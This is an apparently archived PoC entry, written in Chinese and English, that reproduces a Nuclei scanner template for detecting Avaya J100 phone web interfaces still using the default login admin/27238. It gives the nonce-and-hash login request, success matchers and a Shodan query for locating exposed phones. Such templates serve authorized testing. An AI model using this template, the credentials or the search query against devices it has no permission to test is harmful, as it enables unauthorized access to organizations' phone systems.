---
title: 'avaya-phone-default-login: Avaya Phone Web Interface - Default Login'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Avaya Phone Web Interface
published: '2026-05-09'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/avaya-phone-default-login.yaml
biupoc_url: https://poc.biu.life/ti/mAHpETVYTKEl42piwZZUsVWHheOkRkJ9DTZN9C8QApMeu54Exgn-Ry51q7f6mKxFtjSJeycphlDkQf8o6Mk6W-n-YgL1ZMBjf5-vK40Yo4hC
references:
- https://documentation.avaya.com/bundle/InstallandadminJ100seriesIPPhone_r4.1.x/page/Logging_into_web_UI.html
- https://s4e.io/tools/avaya-phone-web-interface-default-login-4733
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/24655616320
- https://www.reddit.com/r/avaya/comments/toydtu/avaya_j179_web_interface_question/
- https://documentation.avaya.com/bundle/InstallandadminJ100seriesIPPhone_r4.1.x/page/Resetting_the_web_UI_password.html
- http://www.vennercorp.com/blog/2015/04/28/what-are-the-default-avaya-admin-passwords/
- https://voipdocs.io/manual-configuration/avaya-manual-configuration
- https://community.spiceworks.com/t/avaya-j179-phones-not-accepting-default-password/825576
- https://documentation.avaya.com/bundle/InstallandadminJ100seriesIPPhone_r4.1.x/page/Password.html
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.3
---

# avaya-phone-default-login: Avaya Phone Web Interface - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/mAHpETVYTKEl42piwZZUsVWHheOkRkJ9DTZN9C8QApMeu54Exgn-Ry51q7f6mKxFtjSJeycphlDkQf8o6Mk6W-n-YgL1ZMBjf5-vK40Yo4hC) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Avaya Phone Web Interface
- **收录日期**：2026-05-09
- **PoC 状态**：Public

## 描述

Avaya phone web interface contains a default login vulnerability. An attacker can obtain access to sensitive information, modify data, and/or execute unauthorized operations.

## PoC

```yaml
id: avaya-phone-default-login

info:
  name: Avaya Phone Web Interface - Default Login
  author: tpierru
  severity: high
  description: |
    Avaya phone web interface contains a default login vulnerability. An attacker can obtain access to sensitive information, modify data, and/or execute unauthorized operations.
  reference:
    - https://documentation.avaya.com/bundle/InstallandadminJ100seriesIPPhone_r4.1.x/page/Logging_into_web_UI.html
  classification:
    cwe-id: CWE-1392
  metadata:
    verified: true
    max-requests: 1
    shodan-query: html:"Avaya J179 Phone"
  tags: default-login,avaya,misconfig

variables:
  username: "admin"
  password: "27238"

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - "{{BaseURL}}/cgi-bin/J100WebServer.cgi?Operation=0"

    extractors:
      - type: kval
        name: nonce
        kval:
          - j100nonce
        internal: true

  - raw:
      - |
        POST /cgi-bin/J100WebServer.cgi?Operation=1 HTTP/1.1
        Host: {{Host}}
        Content-Type: application/x-www-form-urlencoded

        uname={{username}}&psw={{sha256(concat(password,nonce))}}

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - "/cgi-bin/J100WebServer.cgi?Operation=211"
          - "id=\"redirectToDefault"
        condition: or

      - type: word
        part: body
        words:
          - "Invalid username or password"
        negative: true

      - type: status
        status:
          - 200
# digest: 490a00463044022052160b9f254223ce23f031b54483895e9a189cfb7e31d4b0c16a4edb2cea65df022029b40f4ce1e8b27fec261405dfe5545846016b9bb0dc6a4be36e02c1ef3e6535:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_avaya-phone-default-login-avaya-phone-web-interface-default-login.yaml`](../../pocs/2026/2026_avaya-phone-default-login-avaya-phone-web-interface-default-login.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/avaya-phone-default-login.yaml
- https://documentation.avaya.com/bundle/InstallandadminJ100seriesIPPhone_r4.1.x/page/Logging_into_web_UI.html
- https://s4e.io/tools/avaya-phone-web-interface-default-login-4733
- https://github.com/projectdiscovery/nuclei-templates/actions/runs/24655616320
- https://www.reddit.com/r/avaya/comments/toydtu/avaya_j179_web_interface_question/
- https://documentation.avaya.com/bundle/InstallandadminJ100seriesIPPhone_r4.1.x/page/Resetting_the_web_UI_password.html
- http://www.vennercorp.com/blog/2015/04/28/what-are-the-default-avaya-admin-passwords/
- https://voipdocs.io/manual-configuration/avaya-manual-configuration
- https://community.spiceworks.com/t/avaya-j179-phones-not-accepting-default-password/825576
- https://documentation.avaya.com/bundle/InstallandadminJ100seriesIPPhone_r4.1.x/page/Password.html
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.4.3
